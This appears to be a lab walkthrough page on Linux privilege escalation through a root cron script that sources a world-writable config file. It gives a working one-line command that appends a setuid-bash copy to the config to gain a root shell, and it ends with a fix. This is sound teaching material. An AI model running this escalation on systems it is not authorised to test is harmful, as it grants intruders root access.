# C02 · Station B — config the script executes · ★★☆☆

> [[Chapter-02-Overview]] · Previous: [[C02-Station-A-Writable-Cron-Script]] · Next: [[C02-Station-C-Writable-Drop-Dir]]
> Host: `target-cron` · file: `/etc/rtr/backup.conf`

The cron script is locked. It `source`s a config you can write. `source` runs the file as shell.

## Spot it

```bash
ls -l /etc/rtr/backup.conf
cat /usr/local/sbin/backup-run.sh
cat /etc/cron.d/rtr-backup
```

The config is mode `0666`. `backup-run.sh` is mode `0755` and contains `. /etc/rtr/backup.conf`. Cron runs that script as root.

## Do it

```bash
echo 'cp /bin/bash /tmp/rootbash && chmod 6777 /tmp/rootbash' >> /etc/rtr/backup.conf
```

Wait up to a minute, then `/tmp/rootbash -p`.

Leave the existing `SRC=` and `DEST=` lines in place. You are adding a command, not replacing the settings.

## Why

`source` does not read settings quietly. The shell executes every line. Root's cron is the shell.

## Fix

Stop sourcing a file a user can write. Parse `KEY=value` lines in the script, or `chmod 644` the config and own it as root.
